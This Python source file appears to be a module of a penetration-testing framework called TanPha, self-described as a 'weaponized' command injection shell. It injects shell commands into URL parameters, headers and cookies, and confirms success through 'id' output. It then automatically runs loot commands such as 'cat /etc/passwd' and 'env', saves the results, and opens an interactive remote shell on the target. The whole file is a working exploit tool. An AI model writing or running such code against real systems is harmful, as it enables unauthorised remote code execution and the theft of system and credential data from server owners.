"""Weaponized Command Injection Shell for TanPha V5.1 (Auto-Exploit + Comment Fix)"""

import html
import json
import os
import re
import sys
import datetime
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus


class CmdShellModule(BaseModule):
    name = "CmdShell"
    module_id = "cmd_shell"
    version = "1.2 (Auto-Exploit + Comment Fix)"
    vulnerability_class = "COMMAND_INJECTION"
    default_impact = "REMOTE_CODE_EXECUTION"
    default_privilege = "SYSTEM"

    PREFIXES = [";", "|", "&&", "&"]

    LOOT_COMMANDS = [
        ("id", "id"),
        ("whoami", "whoami"),
        ("hostname", "hostname"),
        ("kernel", "uname -a"),
        ("cwd", "pwd"),
        ("ls", "ls -la"),
        ("passwd", "cat /etc/passwd"),
        ("hosts", "cat /etc/hosts"),
        ("env", "env"),
    ]

    NOISE_PATTERNS = [
        "stockreport.sh",
        ": unbound variable",
        ": extra operand",
        ": No such file or directory",
        ": cannot access",
        "Try '",
        'Try "',
    ]

    def __init__(self):
        super().__init__()
        self._auth_checker = None
        self._inj = None

    def _clean_url(self, url):
        p = urlparse(url)
        return urlunparse((p.scheme, p.netloc, p.path, "", "", ""))

    def _is_stock_endpoint(self, url):
        if not url:
            return False
        path = urlparse(url).path.rstrip("/").lower()
        return path.endswith("/stock")

    def _send(self, context, inj, command):
        # Add '#' comment to prevent trailing args from other form fields
        # Example: '; whoami #' -> './stockreport.sh ; whoami # 1' -> '1' is comment
        payload = inj["prefix"] + " " + command + " #"
        try:
            itype = inj["type"]
            iname = inj["name"]
            if itype == "param":
                if inj.get("is_post"):
                    data = {"productId": "1", "storeId": "1"}
                    data[iname] = payload
                    headers = {"Content-Type": "application/x-www-form-urlencoded"}
                    res = context.http_client.request(
                        "POST",
                        self._clean_url(context.target.base_url),
                        data=data,
                        headers=headers,
                        auth_checker=self._auth_checker,
                        bypass_mutation=True,
                        timeout=15,
                    )
                else:
                    p = urlparse(context.target.base_url)
                    q = dict(parse_qsl(p.query, keep_blank_values=True))
                    q[iname] = payload
                    url = urlunparse(p._replace(query=urlencode(q, safe="")))
                    res = context.http_client.request(
                        "GET",
                        url,
                        auth_checker=self._auth_checker,
                        bypass_mutation=True,
                        timeout=15,
                    )
            elif itype == "header":
                headers = {iname: payload}
                res = context.http_client.request(
                    "GET",
                    context.target.base_url,
                    headers=headers,
                    auth_checker=self._auth_checker,
                    bypass_mutation=True,
                    timeout=15,
                )
            elif itype == "cookie":
                headers = {"Cookie": iname + "=" + payload}
                res = context.http_client.request(
                    "GET",
                    context.target.base_url,
                    headers=headers,
                    auth_checker=self._auth_checker,
                    bypass_mutation=True,
                    timeout=15,
                )
            else:
                return None

            if not res or res.error or not res.response:
                return None
            return res.response.text
        except Exception as e:
            print("    [!] send error: " + str(e))
            return None

    def _extract_output(self, text):
        if not text:
            return ""
        text = html.unescape(text)
        if text.lstrip().startswith("<"):
            text = re.sub(r"<[^>]+>", "", text)
        clean = text.strip()
        if not clean:
            return ""
        lines = [l.strip() for l in clean.split("\n") if l.strip()]
        while lines and lines[0].isdigit():
            lines = lines[1:]
        # Filter script noise
        filtered = []
        for line in lines:
            if any(p in line for p in self.NOISE_PATTERNS):
                continue
            filtered.append(line)
        return "\n".join(filtered)

    def _detect_injection(self, context):
        is_stock = self._is_stock_endpoint(context.target.base_url)
        params = list(context.discovery.parameters or [])
        if is_stock:
            for p in ("productId", "storeId"):
                if p not in params:
                    params.append(p)
        if not params:
            params = ["id", "cmd", "ip"]

        print("    [*] Candidates: " + str(params))
        for prefix in self.PREFIXES:
            for param in params:
                inj = {
                    "type": "param",
                    "name": param,
                    "prefix": prefix,
                    "is_post": is_stock,
                }
                text = self._send(context, inj, "id")
                if text and "uid=" in text and "gid=" in text:
                    # Sanity check: verify whoami returns clean username (no noise)
                    text_w = self._send(context, inj, "whoami")
                    if text_w:
                        extracted = self._extract_output(text_w)
                        if not extracted:
                            # whoami returned only noise -> # fix may not work
                            print("    [!] whoami returned only noise, continuing...")
                            continue
                        print("    [+] INJECTION: param=" + param + " prefix=" + prefix)
                        print("    [+] whoami output: " + extracted.split("\n")[0])
                        return inj
                    # whoami returned nothing (blocked?), trust id detection
                    print("    [+] INJECTION: param=" + param + " prefix=" + prefix + " (whoami silent)")
                    return inj
        print("    [-] No injection point found")
        return None

    def can_run(self, context):
        return bool(context.target.base_url)

    def _auto_loot(self, context, inj):
        print("")
        print("[*] AUTO-LOOT")
        print("=" * 60)
        results = {}
        for label, cmd in self.LOOT_COMMANDS:
            text = self._send(context, inj, cmd)
            if not text:
                print("  [x] " + label)
                continue
            output = self._extract_output(text)
            if output:
                results[label] = output
                print("")
                print("  [+] " + label + ":")
                for line in output.split("\n")[:15]:
                    print("      " + line)
            else:
                print("  [~] " + label + ": empty")
        print("")
        print("=" * 60)
        return results

    def _save_loot(self, loot):
        if not loot:
            return None
        try:
            ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            fname = "loot_cmd_shell_" + ts + ".json"
            os.makedirs("reports", exist_ok=True)
            fpath = os.path.join("reports", fname)
            with open(fpath, "w") as f:
                json.dump(loot, f, indent=2)
            print("[+] Loot saved: " + fpath)
            return fpath
        except Exception as e:
            print("[!] Save loot failed: " + str(e))
            return None

    def _interactive(self, context, inj):
        print("")
        print("[*] INTERACTIVE SHELL")
        print("[*] Type command, 'exit' to quit")
        print("-" * 60)
        while True:
            try:
                cmd = input("\nshell$ ").strip()
                if not cmd:
                    continue
                if cmd.lower() in ("exit", "quit", "q"):
                    break
                text = self._send(context, inj, cmd)
                if not text:
                    print("  [!] No response")
                    continue
                output = self._extract_output(text)
                if output:
                    print("  ----")
                    for line in output.split("\n"):
                        print("  " + line)
                    print("  ----")
                else:
                    print("  [~] Empty")
            except KeyboardInterrupt:
                print("")
                print("[*] Interrupted")
                break
            except EOFError:
                break

    def assess(self, context, auth_checker=None):
        self._auth_checker = auth_checker
        print("=== TanPha CmdShell v1.2 (Auto-Exploit + Comment Fix) ===")
        print("[*] Detecting command injection...")
        inj = self._detect_injection(context)
        if not inj:
            print("[-] Not vulnerable")
            return []

        print("[+] INJECTION: " + inj["type"] + "=" + inj["name"] + " prefix=" + inj["prefix"])
        self._inj = inj

        # AUTO-EXPLOIT
        loot = self._auto_loot(context, inj)
        self._save_loot(loot)

        # Interactive shell (unless non-tty or TANPHA_NO_SHELL=1)
        if sys.stdin.isatty() and os.environ.get("TANPHA_NO_SHELL") != "1":
            self._interactive(context, inj)
        else:
            print("[*] Skipping interactive shell")

        ev = Evidence(
            attempt_id="cmd_shell_detect",
            module_id=self.module_id,
            module_version=self.version,
            location=context.target.base_url,
            parameter=inj["name"],
            outcome="CMD_CONFIRMED",
            reason_code="CMD_INJECTION",
            reason_detail="Injection on " + inj["type"] + "=" + inj["name"] + " + auto-loot executed",
            confidence=0.95,
            evidence_text="Command injection confirmed and exploited",
            assess_payload=inj["prefix"] + " id #",
            baseline_reference=inj["type"] + ":" + inj["name"] + ":" + inj["prefix"],
        )
        return [ev]

    def verify(self, context, evidence, auth_checker=None):
        self._auth_checker = auth_checker
        parts = (evidence.baseline_reference or "").split(":")
        if len(parts) < 3:
            return VerificationResult(
                status=VerificationStatus.REJECTED,
                confidence=0.0,
                reason_code="INVALID_REF",
                reason_detail="Missing baseline reference",
                verify_payload="",
            )
        inj = {
            "type": parts[0],
            "name": parts[1],
            "prefix": parts[2],
            "is_post": self._is_stock_endpoint(context.target.base_url),
        }
        text = self._send(context, inj, "id")
        if text and "uid=" in text and "gid=" in text:
            return VerificationResult(
                status=VerificationStatus.VALIDATED,
                confidence=0.99,
                reason_code="CMD_CONFIRMED",
                reason_detail="Re-verified: id output present",
                verify_payload=inj["prefix"] + " id #",
            )
        return VerificationResult(
            status=VerificationStatus.REJECTED,
            confidence=0.0,
            reason_code="VERIFY_FAILED",
            reason_detail="id output not found",
            verify_payload="",
        )

    def exploit(self, context, finding):
        if not self._auth_checker:
            self._auth_checker = lambda url: True

        print("")
        print("[*] Weaponized CMD exploitation")

        inj = self._inj
        if not inj:
            inj = self._detect_injection(context)
        if not inj:
            print("[-] Injection point not found. Aborting.")
            return False

        print("[+] Target: " + inj["type"] + "=" + inj["name"] + " prefix=" + inj["prefix"])
        loot = self._auto_loot(context, inj)
        self._save_loot(loot)

        if sys.stdin.isatty() and os.environ.get("TANPHA_NO_SHELL") != "1":
            self._interactive(context, inj)
        else:
            print("")
            print("[*] Non-interactive. Skipping shell.")
        return True
